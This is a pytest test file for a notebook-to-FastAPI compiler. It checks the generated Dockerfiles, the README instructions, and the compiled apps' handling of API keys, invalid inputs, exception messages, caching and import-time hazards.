import ast
import http.server
import json
import os
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path

import nbformat
import pytest

from backend.compiler import (
    _drop_private_functions,
    _explicit_requirement_package_name,
    _extract_background_overrides,
    _extract_deprecated_functions,
    _extract_excluded_imports,
    _extract_explicit_apt_packages,
    _extract_explicit_requirements,
    _extract_private_function_names,
    _filter_functions_by_name,
    _normalize_distribution_name,
    clear_stale_export_artifacts,
    COMPILE_LOCK,
    compile_notebook,
    compile_notebook_to_api,
    compiling_python_version,
    extract_third_party_imports,
    package_name_for_output_dir,
    resolve_requirements,
    STANDARD_LIBS,
    THIS_TOOLS_OWN_PACKAGE_NAME,
)
from backend.generator.docker_generator import (
    apt_install_content,
    docker_compose_content,
    dockerfile_content,
    env_example_content,
    generate_dockerfile,
    generate_dockerignore,
    generate_docker_compose,
    generate_env_example,
)
from backend.generator.kubernetes_generator import (
    generate_kubernetes_manifest,
    kubernetes_manifest_content,
)

PROJECT_ROOT = Path(__file__).resolve().parents[1]


def test_compiler_pipeline(tmp_path):
    """Compiles the sample notebook into a temporary directory. It used to
    write into the tracked test_generated/ folder (relative to the working
    directory) and only check the files exist -- they already did in git, so
    the test passed even when compile_notebook wrote nothing, and every run
    left tracked files modified."""

    output_dir = tmp_path / "sample_app"

    compile_notebook(
        str(PROJECT_ROOT / "notebooks" / "sample.ipynb"),
        str(output_dir),
    )

    app_source = (output_dir / "app.py").read_text(encoding="utf-8")
    assert "FastAPI(" in app_source
    assert "@app.post('/add'" in app_source or '@app.post("/add"' in app_source
    assert (output_dir / "runtime" / "notebook_module.py").is_file()
    assert "fastapi" in (output_dir / "requirements.txt").read_text(encoding="utf-8").lower()
    assert "uvicorn" in (output_dir / "Dockerfile").read_text(encoding="utf-8")


def test_compiler_pipeline_dockerfile_runs_as_non_root_with_a_healthcheck(tmp_path):
    """Confirmed exploitable before this fix: the generated Dockerfile had
    no USER directive (the container ran as root, needlessly widening the
    blast radius of any RCE-class bug) and no HEALTHCHECK, even though
    the generated app already exposes GET /health for exactly that
    purpose -- so orchestrators (Compose, Swarm, a bare `docker run`) had
    no way to tell a hung/crashed process apart from a healthy one.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    dockerfile = (output_dir / "Dockerfile").read_text(encoding="utf-8")

    assert "USER appuser" in dockerfile
    assert "HEALTHCHECK" in dockerfile
    assert "/health" in dockerfile
    # USER must come after the app's files are owned by that user, and
    # before the CMD that actually runs the app as it.
    assert dockerfile.index("chown") < dockerfile.index("USER appuser") < dockerfile.index("CMD [")


def test_compiler_pipeline_dockerfile_sets_unbuffered_and_no_bytecode_env_vars(
    tmp_path,
):
    """Confirmed missing before this fix: without PYTHONUNBUFFERED=1, a
    container's stdout is block-buffered (never a real terminal), so
    uvicorn's own request logs and any print() the notebook's own code
    does can sit unflushed for a long time or be lost entirely if the
    container is killed -- exactly the real-time output `docker logs` and
    any log-aggregation pipeline are expected to see. Without
    PYTHONDONTWRITEBYTECODE=1, the container writes a .pyc cache into its
    writable layer on every cold start -- the exact kind of artifact this
    project already treats as noise to exclude everywhere else it can
    appear (see EXCLUDED_GENERATED_DIR_NAMES in backend/inspector.py) --
    and would outright fail on a container run with a read-only root
    filesystem.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    dockerfile = (output_dir / "Dockerfile").read_text(encoding="utf-8")

    assert "ENV PYTHONUNBUFFERED=1" in dockerfile
    assert "ENV PYTHONDONTWRITEBYTECODE=1" in dockerfile
    # Set immediately after FROM, before anything that runs Python (pip,
    # then the app itself), so both apply universally rather than only
    # to some later step.
    assert (
        dockerfile.index("FROM python")
        < dockerfile.index("ENV PYTHONUNBUFFERED=1")
        < dockerfile.index("RUN pip install")
    )


def test_generate_dockerfile_sets_unbuffered_and_no_bytecode_env_vars(tmp_path):

    output_path = tmp_path / "Dockerfile"

    generate_dockerfile(str(output_path), "generated")

    dockerfile = output_path.read_text(encoding="utf-8")

    assert "ENV PYTHONUNBUFFERED=1" in dockerfile
    assert "ENV PYTHONDONTWRITEBYTECODE=1" in dockerfile


def test_generate_dockerfile_cmd_actually_honors_port_env_var_at_runtime(tmp_path):
    """Most real PaaS deploy targets (Cloud Run, Render, Heroku, ...)
    assign the container's listening port via a $PORT environment variable
    at start time and require the process to actually bind to it -- there
    is no fixed port they'll forward to instead. Before this, CMD was a
    plain exec-form array with "--port", "8000" hardcoded, which -- with
    no shell involved in exec form -- couldn't read $PORT at all no matter
    what a deploy target set it to.

    Runs the Dockerfile's actual CMD shell command (with `uvicorn` swapped
    for `echo` so no real server needs to start) to prove $PORT is
    genuinely substituted by the shell at container start, not just
    present as literal text somewhere in the Dockerfile.
    """

    output_path = tmp_path / "Dockerfile"

    generate_dockerfile(str(output_path), "generated")

    dockerfile = output_path.read_text(encoding="utf-8")

    cmd_line = next(
        line for line in dockerfile.splitlines()
        if line.startswith('CMD ["sh", "-c",')
    )
    shell_command = json.loads(cmd_line[len("CMD "):])[2]
    shell_command = shell_command.replace("uvicorn", "echo", 1)

    default_result = subprocess.run(
        ["sh", "-c", shell_command], capture_output=True, text=True
    )
    assert "--port 8000" in default_result.stdout

    custom_env = dict(os.environ)
    custom_env["PORT"] = "8080"

    custom_result = subprocess.run(
        ["sh", "-c", shell_command],
        capture_output=True,
        text=True,
        env=custom_env,
    )
    assert "--port 8080" in custom_result.stdout


def test_generate_dockerfile_healthcheck_actually_honors_port_env_var_at_runtime(
    tmp_path,
):
    """The HEALTHCHECK must probe whatever port uvicorn actually bound to
    (see the CMD test above), not a stale hardcoded 8000 -- otherwise a
    deploy target assigning a non-default $PORT would leave Docker
    reporting the container "unhealthy" forever, regardless of how healthy
    the app inside it actually is.

    Runs the Dockerfile's actual HEALTHCHECK python snippet against a real
    local HTTP server bound to a non-default port, with $PORT set to match
    -- confirming it resolves and reaches that exact port rather than only
    checking the Dockerfile's text for the right substring.
    """

    output_path = tmp_path / "Dockerfile"

    generate_dockerfile(str(output_path), "generated")

    dockerfile = output_path.read_text(encoding="utf-8")

    healthcheck_line = next(
        line for line in dockerfile.splitlines()
        if line.strip().startswith("CMD python -c")
    )
    snippet = healthcheck_line.split('CMD python -c "', 1)[1].rsplit('"', 1)[0]

    class _Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.end_headers()

        def log_message(self, *args):
            pass

    server = http.server.HTTPServer(("127.0.0.1", 0), _Handler)
    port = server.server_address[1]
    server_thread = threading.Thread(target=server.serve_forever, daemon=True)
    server_thread.start()

    try:
        custom_env = dict(os.environ)
        custom_env["PORT"] = str(port)

        result = subprocess.run(
            [sys.executable, "-c", snippet],
            capture_output=True,
            text=True,
            env=custom_env,
            timeout=10,
        )
        assert result.returncode == 0, result.stderr
    finally:
        server.shutdown()
        server_thread.join(timeout=5)


def test_compiler_pipeline_example_payload_is_a_list_for_an_optional_list_parameter(
    tmp_path,
):
    """Confirmed exploitable before this fix: normalize_type_annotation
    (backend/parser/ast_parser.py) peeled "Optional[" off
    "Optional[List[float]]" with a blind ".replace(']', '')" that
    stripped *every* closing bracket in the string, corrupting the
    surviving "List[float]]" into the mismatched "List[float" instead of
    "List[float]" -- which matched none of the type_defaults lookups, so
    an extremely common real-world signature like
    `scores: Optional[List[float]] = None` baked a `None` example into
    the generated app's own OpenAPI schema for a field that's actually a
    list.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from typing import List, Optional\n\n"
            "def summarize(scores: Optional[List[float]] = None) -> int:\n"
            "    return len(scores) if scores else 0\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    app_source = (output_dir / "app.py").read_text(encoding="utf-8")

    assert "'example': {'scores': []}" in app_source
    assert "'example': {'scores': None}" not in app_source


def test_compiler_pipeline_example_payload_actually_validates_for_date_and_uuid_params(
    tmp_path,
):
    """Confirmed exploitable before this fix: generate_example_payload
    (backend/parser/ast_parser.py) had no entry for "date"/"UUID" (or
    "datetime"/"time"/"Decimal") in its own type_defaults map, so a
    `def f(event_date: date)` parameter baked a `None` example into the
    generated app's own OpenAPI schema -- exactly what generate_curl_
    commands/generate_postman_collection's own "ready-to-paste (or
    execute)" commands, and a default `app-call`, would actually POST.
    Verified end to end, not just that the example value looks right:
    POSTing that exact example_payload against a real compiled endpoint
    must succeed (200), not fail Pydantic's own real validation (422).
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from datetime import date\n"
            "from uuid import UUID\n\n"
            "def schedule_event(event_date: date, owner: UUID) -> str:\n"
            "    return f'{owner}:{event_date}'\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook
from backend.inspector import inspect_notebook_data

compile_notebook({str(notebook_path)!r}, "generated")

data = inspect_notebook_data({str(notebook_path)!r})
[func] = data["functions"]
example_payload = func["example_payload"]
assert example_payload == {{
    "event_date": "2024-01-01",
    "owner": "00000000-0000-0000-0000-000000000000",
}}, example_payload

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
response = client.post(
    "/schedule_event", json=example_payload,
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert response.status_code == 200, response.text

print("EXAMPLE_PAYLOAD_DATE_UUID_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "EXAMPLE_PAYLOAD_DATE_UUID_E2E_OK" in proc.stdout


def test_compiled_app_answers_401_not_500_for_a_non_ascii_api_key(tmp_path):
    """hmac.compare_digest raises TypeError for a str with non-ASCII
    characters, so `X-API-Key: clé` used to answer 500 instead of 401."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
for key in ("cl\\xe9".encode("latin-1"), "\\u043a\\u043b\\u044e\\u0447".encode("utf-8")):
    response = client.post(
        "/add", json={{"a": 1, "b": 2}}, headers={{"X-API-Key": key}},
    )
    assert response.status_code == 401, (key, response.status_code)

ok = client.post(
    "/add", json={{"a": 1, "b": 2}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert ok.status_code == 200, ok.text

print("NON_ASCII_API_KEY_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "NON_ASCII_API_KEY_OK" in proc.stdout


def test_compiled_app_bounds_and_survives_notebook_exception_messages(tmp_path):
    """A notebook exception's text goes into the 500 body: a 100000-character
    message was returned whole, and an exception whose __str__ raises gave a
    bare "Internal Server Error" with no detail."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "class Boom(Exception):\n"
            "    def __str__(self):\n        raise RuntimeError('str fails')\n"
            "def big() -> int:\n    raise ValueError('x' * 100000)\n"
            "def unprintable() -> int:\n    raise Boom()\n"
            "def small() -> int:\n    raise KeyError('missing')\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

big = client.post("/big", json={{}}, headers=headers)
assert big.status_code == 500 and len(big.text) < 1300, len(big.text)
assert "truncated, 100000 characters" in big.json()["detail"]

unprintable = client.post("/unprintable", json={{}}, headers=headers)
assert unprintable.status_code == 500, unprintable.status_code
assert unprintable.json()["detail"] == "'unprintable' raised Boom: <message unavailable>"

small = client.post("/small", json={{}}, headers=headers)
assert small.json()["detail"] == "'small' raised KeyError: 'missing'"

print("ERROR_DETAIL_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ERROR_DETAIL_OK" in proc.stdout


def test_compiled_app_hides_notebook_exception_messages_when_asked(tmp_path):
    """NOTEBOOK_API_HIDE_ERROR_DETAILS=true keeps exception text (paths, tokens)
    out of 500 bodies; the exception type is still named."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "class Boom(Exception):\n"
            "    def __str__(self):\n        raise RuntimeError('str fails')\n"
            "def big() -> int:\n    raise ValueError('x' * 100000)\n"
            "def unprintable() -> int:\n    raise Boom()\n"
            "def small() -> int:\n    raise KeyError('missing')\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

for name in ("big", "unprintable", "small"):
    response = client.post("/" + name, json={{}}, headers=headers)
    assert response.status_code == 500, response.text
    assert "details hidden" in response.json()["detail"], response.text
    assert "missing" not in response.text and "xxxx" not in response.text

print("HIDDEN_DETAIL_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        env=dict(os.environ, NOTEBOOK_API_HIDE_ERROR_DETAILS="true"),
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "HIDDEN_DETAIL_OK" in proc.stdout


def test_compiled_app_rejects_unrecognized_boolean_env_values(tmp_path):
    """NOTEBOOK_API_REQUIRE_CUSTOM_KEY=enabled (or a typo like "ture") was
    silently read as false, leaving the public default key accepted. Flags
    now accept true/false spellings and fail at startup on anything else."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    setup = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")
"""
    proc = subprocess.run(
        [sys.executable, "-c", setup], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )
    assert proc.returncode == 0, proc.stdout + proc.stderr

    def import_app(value):
        env = dict(os.environ, NOTEBOOK_API_REQUIRE_CUSTOM_KEY=value)
        return subprocess.run(
            [sys.executable, "-c", "import generated.app"],
            cwd=str(workdir), env=env, capture_output=True, text=True, timeout=60,
        )

    typo = import_app("enabled")
    assert typo.returncode != 0
    assert "NOTEBOOK_API_REQUIRE_CUSTOM_KEY must be true or false, got 'enabled'" in typo.stderr

    # "false"/"off"/"no" still start; "y" turns the flag on (refusing the
    # public default key), which is a different, deliberate startup error.
    for value in ("false", "OFF", "no", "0", ""):
        assert import_app(value).returncode == 0, value
    on = import_app("y")
    assert on.returncode != 0
    assert "must be true or false" not in on.stderr


def test_response_cache_keeps_dict_argument_key_order_distinct(tmp_path):
    """The cache key used sort_keys=True, so {"a":1,"b":2} and {"b":2,"a":1}
    shared one cached answer even though a function iterating the dict
    returns different results for them."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: cache 60\n"
            "def keys(d: dict) -> str:\n    return ','.join(d)\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
first = client.post("/keys", json={{"d": {{"a": 1, "b": 2}}}}, headers=headers)
second = client.post("/keys", json={{"d": {{"b": 2, "a": 1}}}}, headers=headers)
again = client.post("/keys", json={{"d": {{"b": 2, "a": 1}}}}, headers=headers)
assert first.json() == {{"result": "a,b"}}, first.text
assert second.json() == {{"result": "b,a"}}, second.text
assert again.json() == {{"result": "b,a"}}, again.text

print("CACHE_KEY_ORDER_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CACHE_KEY_ORDER_OK" in proc.stdout


def test_compiled_app_answers_422_not_500_for_a_nan_request_value(tmp_path):
    """{"x": NaN} fails validation for an int field, and the 422 payload echoed
    the NaN back as `input`, which JSONResponse refuses to serialize -- a bare
    500 Internal Server Error instead of a validation error."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{
    "X-API-Key": "notebook-to-api-dev-key",
    "Content-Type": "application/json",
}}
for body in (b'{{"a": NaN, "b": 1}}', b'{{"a": Infinity, "b": 1}}', b'{{"a": 1, "b": -Infinity}}'):
    response = client.post("/add", content=body, headers=headers)
    assert response.status_code == 422, (body, response.status_code, response.text)
    assert response.json()["detail"][0]["loc"][-1] in ("a", "b")

print("NAN_422_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "NAN_422_OK" in proc.stdout


def test_import_time_hazards_flag_a_name_a_def_header_uses_but_the_notebook_never_binds():
    """`def f(x: Undefined)`, an undefined default or decorator compiled and
    validated cleanly, then failed with a bare NameError at startup; it is now
    reported with its cell and line. Bound names, builtins, body-only uses,
    star imports and lazy annotations are left alone."""
    from backend.compiler import _find_import_time_hazards

    def found(*cells):
        return [
            (h["cell"], h["line"], h["call"])
            for h in _find_import_time_hazards(list(cells))
            if h["kind"] == "undefined_name"
        ]

    assert sorted(found("x = 1\n", "def f(a: Undefined, b: int = LIMIT) -> int:\n    return 1\n")) == [
        (2, 1, "LIMIT"), (2, 1, "Undefined"),
    ]
    assert found("@undefined_deco\ndef f() -> int:\n    return 1\n") == [(1, 1, "undefined_deco")]
    assert found("class A(Base):\n    pass\n") == [(1, 1, "Base")]
    assert found("import pandas as pd\nLIMIT = 3\ndef f(a: pd.DataFrame, b: int = LIMIT, c: list = None) -> int:\n    return helper()\n") == []
    assert found("from m import *\ndef f(a: Undefined) -> int:\n    return 1\n") == []
    assert found("from __future__ import annotations\ndef f(a: Undefined) -> int:\n    return 1\n") == []


@pytest.mark.skipif(sys.version_info < (3, 12), reason="PEP 695 syntax needs Python 3.12+")
def test_import_time_hazards_treat_pep695_type_parameters_as_bound():
    """`def f[T](x: T) -> T` is valid and runs; T was reported as an undefined
    name that "raises NameError" at startup."""
    from backend.compiler import _find_import_time_hazards

    def found(source):
        return [h["call"] for h in _find_import_time_hazards([source]) if h["kind"] == "undefined_name"]

    assert found("def f[T](x: T) -> T:\n    return x\n") == []
    assert found("class Box[T, *Ts, **P](Base[T]):\n    pass\n") == ["Base"]
    assert found("def f[T](x: T, y: Other) -> T:\n    return x\n") == ["Other"]


def test_import_time_hazards_flag_a_top_level_loop_that_never_ends():
    """`while True:` with no `break` at module level never finishes importing,
    so the compiled app hangs on startup -- and compile said nothing."""
    from backend.compiler import _find_import_time_hazards

    def kinds(source):
        return [h["kind"] for h in _find_import_time_hazards([source])]

    endless = "import time\nwhile True:\n    time.sleep(1)\n"
    assert kinds(endless) == ["infinite_loop"]
    assert kinds("while 1:\n    pass\n") == ["infinite_loop"]

    # A break of its own ends it, however it is nested in ifs/try blocks.
    assert kinds("while True:\n    if ready():\n        break\n") == []
    assert kinds("while True:\n    try:\n        x = 1\n    except Exception:\n        break\n") == []
    # A break that belongs to an inner loop or function does not.
    assert kinds("while True:\n    for i in range(3):\n        break\n") == ["infinite_loop"]
    # Not at module level / not endless / guarded.
    assert kinds("def serve():\n    while True:\n        pass\n") == []
    assert kinds("while running:\n    pass\n") == []
    assert kinds("if __name__ == '__main__':\n    while True:\n        pass\n") == []


def test_write_requirements_warns_about_unpinned_libraries(tmp_path, capsys):
    """A notebook library that isn't installed where the compile runs is
    written to requirements.txt without a version -- the image then builds with
    whatever pip resolves that day -- and the compile said nothing about it."""
    from backend.compiler import write_requirements

    write_requirements(
        ["pytest", "notebook_dep_that_is_not_installed"], str(tmp_path)
    )

    out = capsys.readouterr().out
    lines = (tmp_path / "requirements.txt").read_text(encoding="utf-8").splitlines()
    assert "notebook_dep_that_is_not_installed" in lines
    assert any(line.startswith("pytest==") for line in lines)
    assert "Not version-pinned in requirements.txt: notebook_dep_that_is_not_installed." in out
    assert "pytest==" not in out.split("Not version-pinned")[1]

    # Everything pinned: no warning.
    write_requirements(["pytest"], str(tmp_path))
    assert "Not version-pinned" not in capsys.readouterr().out


def test_compiled_app_starts_when_an_annotation_names_something_the_notebook_never_defines(tmp_path):
    """`def f(x: 'Undefined')` runs fine in the notebook (a quoted annotation is
    never evaluated), but the generated model referenced
    `notebook_module.Undefined` and the app crashed on import with an
    AttributeError. The parameter now falls back to Any."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "class Known:\n    pass\n"
            "def f(x: 'Undefined', k: 'Known' = None) -> int:\n    return 1\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
response = client.post(
    "/f", json={{"x": {{"any": "value"}}}},
    headers={{"X-API-Key": "notebook-to-api-dev-key"}},
)
assert response.status_code == 200, response.text
assert response.json() == {{"result": 1}}, response.text
import generated.runtime.notebook_module as nb
assert not hasattr(nb, "Known") or nb.Known.__name__ == "Known"

print("UNDEFINED_ANNOTATION_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNDEFINED_ANNOTATION_OK" in proc.stdout


def test_generated_readme_documents_loading_dot_env_for_a_local_run(tmp_path):
    """Copying .env.example to .env only works with docker compose: uvicorn
    ignores it, so a custom NOTEBOOK_API_KEY in .env left the public default
    key accepted when running locally per the README. The README now documents
    loading it into the shell; run those exact commands and check they work."""
    import re
    import subprocess
    import sys

    from backend.compiler import compile_notebook

    notebook_path = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook_path, "def f(n: int) -> int:\n    return n\n")
    output_dir = tmp_path / "work" / "myapp"
    compile_notebook(str(notebook_path), str(output_dir))

    readme = (output_dir / "README.md").read_text(encoding="utf-8")
    local = readme.split("## Running locally", 1)[1].split("## Authentication", 1)[0]
    blocks = re.findall(r"```bash\n(.*?)```", local, re.DOTALL)
    env_block = next(block for block in blocks if "set -a" in block)
    assert "`uvicorn` does not" in local

    # Run the documented commands for real, with a custom key in .env.
    (output_dir / ".env.example").write_text(
        (output_dir / ".env.example").read_text(encoding="utf-8").replace(
            "# NOTEBOOK_API_KEY=", "NOTEBOOK_API_KEY=my-own-key"
        ).replace("# NOTEBOOK_API_ALLOWED_ORIGINS=", "NOTEBOOK_API_ALLOWED_ORIGINS=https://app.example.com"),
        encoding="utf-8",
    )
    check = (
        "from fastapi.testclient import TestClient\n"
        "import myapp.app as a\n"
        "c = TestClient(a.app)\n"
        "post = lambda k: c.post('/f', json={'n': 1}, headers={'X-API-Key': k}).status_code\n"
        "print(post('my-own-key'), post('notebook-to-api-dev-key'))\n"
    )
    proc = subprocess.run(
        ["sh", "-c", env_block + f"\n{sys.executable} -c \"$CHECK\"\n"],
        cwd=output_dir.parent, capture_output=True, text=True,
        env={**os.environ, "CHECK": check},
    )
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert proc.stdout.strip().splitlines()[-1] == "200 401"


def test_stub_style_ellipsis_default_does_not_break_openapi_or_docs(tmp_path):
    """`def f(x: int = ...)` parsed to the Ellipsis object, which became the
    field's example and made GET /openapi.json -- so /docs and every SDK
    export -- answer 500 even though calling the endpoint worked."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def f(x: int = ..., *, y: str = ...) -> int:\n    return x\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

for path in ("/openapi.json", "/docs"):
    response = client.get(path)
    assert response.status_code == 200, (path, response.status_code)

schema = client.get("/openapi.json").json()["components"]["schemas"]["FRequest"]
assert sorted(schema["required"]) == ["x", "y"], schema
assert schema["example"] == {{"x": 0, "y": ""}}, schema["example"]

ok = client.post("/f", json={{"x": 3, "y": "a"}}, headers=headers)
assert ok.status_code == 200 and ok.json() == {{"result": 3}}, ok.text
assert client.post("/f", json={{}}, headers=headers).status_code == 422

print("ELLIPSIS_DEFAULT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ELLIPSIS_DEFAULT_OK" in proc.stdout


def test_compiling_python_version_matches_the_running_interpreter():

    version = compiling_python_version()

    assert version == f"{sys.version_info.major}.{sys.version_info.minor}"


def test_generate_dockerfile_defaults_to_python_3_11_when_not_specified(tmp_path):
    """Preserves generate_dockerfile's previous behavior for a direct
    caller that doesn't pass python_version -- only compile_notebook_to_api
    (via compiling_python_version()) is expected to override it.
    """

    output_path = tmp_path / "Dockerfile"

    generate_dockerfile(str(output_path), "generated")

    assert "FROM python:3.11-slim" in output_path.read_text(encoding="utf-8")


def test_generate_dockerfile_uses_the_given_python_version(tmp_path):

    output_path = tmp_path / "Dockerfile"

    generate_dockerfile(str(output_path), "generated", python_version="3.12")

    assert "FROM python:3.12-slim" in output_path.read_text(encoding="utf-8")


def test_apt_install_content_is_empty_for_no_packages():

    assert apt_install_content(None) == ""
    assert apt_install_content([]) == ""


def test_apt_install_content_lists_every_package_on_one_line():

    content = apt_install_content(["libpq-dev", "gcc"])

    assert "RUN apt-get update && apt-get install -y --no-install-recommends" in content
    assert "libpq-dev gcc" in content
